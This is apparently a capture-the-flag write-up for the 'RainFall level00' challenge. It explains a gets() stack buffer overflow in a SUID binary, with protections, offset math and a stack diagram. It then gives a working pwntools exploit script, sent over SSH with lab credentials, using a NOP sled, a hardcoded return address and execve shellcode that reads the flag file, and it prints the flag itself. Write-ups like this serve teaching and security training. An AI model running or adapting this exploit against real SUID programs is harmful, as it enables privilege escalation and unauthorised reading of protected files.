# RainFall level00 — `case`

- **Goal**: Exploit the SUID binary `/home/level00/case` (SUID flag00, uid 1017) to read `/home/flag00/.pass`.
- **Flag**: `czugaihitjx0lys47blkh0qwtzz1c9g6`
- **Vulnerability**: `gets()` in `auth_loop` — stack buffer overflow with no bounds check (CWE-242).
- **Technique**: hijack RIP with shellcode placed on the stack → `execve("/bin/cat", flag)`.

---

## 1. Protections

| Protection | State | Impact |
| --- | --- | --- |
| Stack Canary | None | Return address can be overwritten directly |
| NX | None (RWE stack) | Shellcode on the stack is executable |
| ASLR | Disabled (`=0`) | Stack address is fixed |
| SUID | Owned by flag00 | euid=flag00 → can read the flag |

---

## 2. Vulnerability & Offset

`auth_loop()` has a simple frame: only `char credentials[64]` + `int sid`.
`gets([rbp-0x50])` reads input with no length check and overruns the stack.

```
[rbp-0x50] credentials[64] + padding = 76
[rbp-0x04] int sid                   =  4   (80 = 0x50 so far)
[rbp]      Saved RBP                 =  8   (88 so far)
[rbp+0x08] Return Address (RIP)      =  8   <- target
```

**→ Offset to the return address = 88.**

### Stack diagram — frame of `auth_loop` at `gets()`

```
               ┌─────────────────────────────────┐  high addr
               │ shellcode: execve("/bin/cat",…)  │ ◄── SHELLCODE
               │ NOP sled  (0x200 bytes of 0x90)  │ ◄── b"\x90"*0x200   ← RET_ADDR points in here
               ├─────────────────────────────────┤
   rbp+0x08    │ return address            (8)    │ ◄── p64(RET_ADDR)
               ├─────────────────────────────────┤
   rbp+0x00    │ saved RBP                 (8)    │ ◄──┐
               ├─────────────────────────────────┤    │ b"\x90"*88  (pad up to the ret slot)
   rbp-0x04    │ int sid                   (4)    │ ◄──┤
               ├─────────────────────────────────┤    │
   rbp-0x50    │ credentials[64]          (64)    │ ◄──┘  gets() starts here, writes upward ▲
               └─────────────────────────────────┘  low addr

payload = b"\x90"*88  +  p64(RET_ADDR)  +  b"\x90"*0x200 + SHELLCODE
          └ pad to ret ┘  └ overwrite  ┘  └ sled + code (placed above the ret slot) ┘
```

The sled + shellcode are written *above* the return slot; `RET_ADDR` is a fixed
stack address (ASLR off) that lands somewhere in the sled, so RIP slides down into
the shellcode wherever it hits.

> Fill the padding so it **does not match** the correct answer, routing `verify_credentials` down the FAIL (else) branch.
> (The success branch dereferences `sid`, already corrupted by the overflow, and crashes before `ret`.)

---

## 3. Exploit

Delivery is **pwntools + SSH, single-shot**: the script runs on the attacker, connects to
the VM (`ssh(host='localhost', port=4242)`) and runs the target with `shell.process`.
ASLR is off, so the stack address is fixed — found once by scanning, then **hardcoded**
(`RET_ADDR = 0x7fffffffef00`, i.e. `[stack] end − 0x100`).

```python
from pwn import *
context.clear(arch='amd64', os='linux')

SHELLCODE = (b"\xeb\x15\x5f\x48\x8d\x77\x09..."   # execve("/bin/cat", "/home/flag00/.pass")
             ...)
PAD, RET_ADDR = 88, 0x7fffffffef00    # fixed stack addr landing in the NOP sled (ASLR off)

shell = ssh(host='localhost', user='level00', port=4242, password='level00')
io = shell.process(['/home/level00/case'], env={})    # env={} to match the measured layout

payload = b'\x90'*PAD + p64(RET_ADDR) + b'\x90'*0x200 + SHELLCODE
io.sendline(payload)                  # gets() overflow: RIP lands in the sled -> shellcode
print(io.recvall(timeout=2).decode(errors='replace'))    # /bin/cat prints the flag
```

- Constraint: `gets()` stops at newline, so no `0x0a` in the address/shellcode (`0x00` is harmless — `gets` does not stop on NUL).
- The return address points into the NOP sled → wherever we land, we slide into the shellcode.
- Run it via `resources/run.sh` (local runner); `run_all.sh` chains all 16 levels.

**Shellcode** `execve("/bin/cat", ["/bin/cat","/home/flag00/.pass"], NULL)` (NUL-free):

```nasm
eb 15        jmp  +0x15
5f           pop  rdi              ; rdi = &"/bin/cat"
48 8d 77 09  lea  rsi, [rdi+9]     ; rsi = &"/home/flag00/.pass"
48 31 c0     xor  rax, rax
50 56 57     push NULL; push rsi; push rdi   ; argv
48 89 e6     mov  rsi, rsp
48 31 d2     xor  rdx, rdx         ; envp = NULL
b0 3b 0f 05  mov al,0x3b; syscall  ; execve
e8 e6ffffff  call -0x1a
"/bin/cat\0/home/flag00/.pass\0"
```

> Why `cat`: `execve` keeps euid=flag00 and `cat` does not drop privileges, so no `setreuid` needed.
> `cat` prints its argument file and exits, so there is no shell-input (EOF) problem.

---

## 4. Likely Q&A

- **Vulnerability?** → `gets` stack BOF in `auth_loop` (offset 88).
- **Why the FAIL branch?** → The success branch crashes on the corrupted `sid`; FAIL reaches `ret` cleanly.
- **Why cat?** → We only need to read the flag; euid is kept, so no `setreuid`/shell input required.
- **0x00 in the address?** → `gets` only stops on newline, not NUL, so it is harmless.

## References
- `gets(3)` (CWE-242): https://man7.org/linux/man-pages/man3/gets.3.html
- CWE-121 Stack BOF: https://cwe.mitre.org/data/definitions/121.html
